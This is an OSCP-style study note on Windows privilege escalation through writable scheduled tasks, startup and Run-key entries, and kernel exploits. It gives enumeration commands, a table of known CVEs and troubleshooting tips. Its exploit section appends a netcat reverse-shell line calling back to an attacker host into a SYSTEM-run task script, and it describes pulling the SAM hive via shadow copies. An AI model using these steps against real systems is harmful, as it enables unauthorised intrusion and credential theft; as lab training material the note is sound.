---
tags: [oscp, privesc, windows, scheduled-tasks, kernel]
aliases: [Scheduled Tasks, Windows Kernel Exploits, Startup Apps]
---

# :LiAlarmClock: Scheduled Tasks, Startup & Kernel

Back to [[00 - Windows PrivEsc MOC]]

## Scheduled tasks

A task running as SYSTEM/admin that executes a **binary or script you can write to** = escalation.

### Enumerate
```cmd
schtasks /query /fo LIST /v

schtasks /query /fo LIST /v | findstr /i "TaskName Run As User Task To Run"

:: PowerShell
Get-ScheduledTask | Where-Object {$_.State -eq "Ready"}
```
For each interesting task note: **who it runs as**, **what it runs**, **trigger/schedule**.

### Exploit
```cmd
:: Check perms on the target binary/script
accesschk.exe /accepteula -quvw "C:\Scripts\task.bat"

icacls "C:\Scripts\task.bat"

:: If writable, replace its contents with your payload and wait for the trigger
echo C:\tools\nc.exe <KALI> 443 -e cmd.exe >> C:\Scripts\task.bat
```
> [!tip] If the task runs every minute (common in labs), start your listener and wait. Confirm the run-as account before assuming SYSTEM.

## Startup applications (AutoRuns)

Writable startup binaries run when an admin logs in.
```cmd
:: Startup folders
dir "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"

dir "C:\Users\<admin>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"

:: Run keys
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run

reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run

accesschk.exe /accepteula -wvu "C:\Program Files\Autorun Program"
```
PowerUp `Invoke-AllChecks` flags modifiable autoruns.

## :LiBomb: Kernel exploits (last resort)

> [!warning] Use kernel exploits only after misconfig paths are exhausted
> They can **crash the box** (BSOD), costing you points and time. Prefer a misconfig. On the exam, snapshot/note state and know the exploit is for the exact OS+arch.

### Identify missing patches
```cmd
:: note OS version/build + hotfix list
systeminfo

wmic qfe get HotFixID
```
Feed `systeminfo` output into a suggester **on Kali**:
```bash
:: Windows Exploit Suggester - Next Generation
wesng systeminfo.txt

python wes.py systeminfo.txt
```
Or use **Sherlock.ps1** / **Watson** on-target (PowerShell).

### Classic candidates (match exactly to OS/build)
| Exploit | Target |
|---------|--------|
| MS16-032 | Win7–10 / 2008–2012 (secondary logon) |
| MS15-051 | Win7/2008 (ClientCopyImage) |
| MS16-135 | Win10/2016 (win32k) |
| **PrintNightmare** (CVE-2021-1675/34527) | Spooler, broad |
| **HiveNightmare / SeriousSAM** (CVE-2021-36934) | readable SAM via shadow copies |
| **CVE-2021-1732** | Win10/2019 win32k |

> [!note] Many "kernel" findings are really privilege/misconfig issues — exhaust [[03 - Token Privileges Overview]], [[00 - Service Misconfigs Index]], and [[04 - Windows Credential Hunting]] first.

### HiveNightmare quick check (if applicable)
```cmd
:: Are SAM/SYSTEM readable via shadow copies?
icacls C:\Windows\System32\config\SAM

:: "BUILTIN\Users:(I)(RX)" present → vulnerable; grab via \\?\GLOBALROOT\...\HarddiskVolumeShadowCopy
```

## :LiTriangleAlert: Common errors & fixes

> [!bug] Edited a task's script but it never runs
> - It may not be due yet, or you can't see its real schedule. Use **schtasks /query /fo LIST /v** and note `Next Run Time`; wait it out.
> - The task runs as a user who isn't SYSTEM/admin → check `Run As User`; you only inherit that account.
> - The script path you edited isn't the one the task calls (symlink / different copy). Re-read `Task To Run`.

> [!bug] `schtasks /run /tn <task>` → Access denied
> You can't force-run it. Rely on its schedule, or trigger the condition it waits on (logon, idle). For logon-triggered tasks, you may need an admin logon you can't cause — pick a different path.

> [!bug] Kernel exploit compiles on Kali but fails on target
> - **Arch mismatch** (x86 vs x64). Compile for the target arch or grab the right precompiled binary.
> - Missing runtime/DLL. Prefer self-contained exploits.
> - Wrong build number — kernel exploits are build-specific. Re-match `systeminfo` exactly; a near-miss will just crash it.

> [!bug] Exploit ran, box froze / BSOD
> This is the risk. If you have a revert option, revert; otherwise wait for the box to recover. **Always exhaust misconfig paths before kernel exploits.**

> [!bug] wesng shows 100 "vulnerabilities"
> Most are noise. Filter to ones with a **public exploit** and that match a **SYSTEM privesc** (not DoS/info-leak). Cross-check the CVE has a working PoC for the exact build.

## :LiCircleCheck: Final triage for this note
- [ ] Scheduled tasks → writable target + runs as SYSTEM?
- [ ] Startup/Run-key binaries writable?
- [ ] `systeminfo` → suggester → exact-match kernel exploit (only if misconfigs exhausted)

Everything condensed → [[99 - Windows PrivEsc Playbook]].
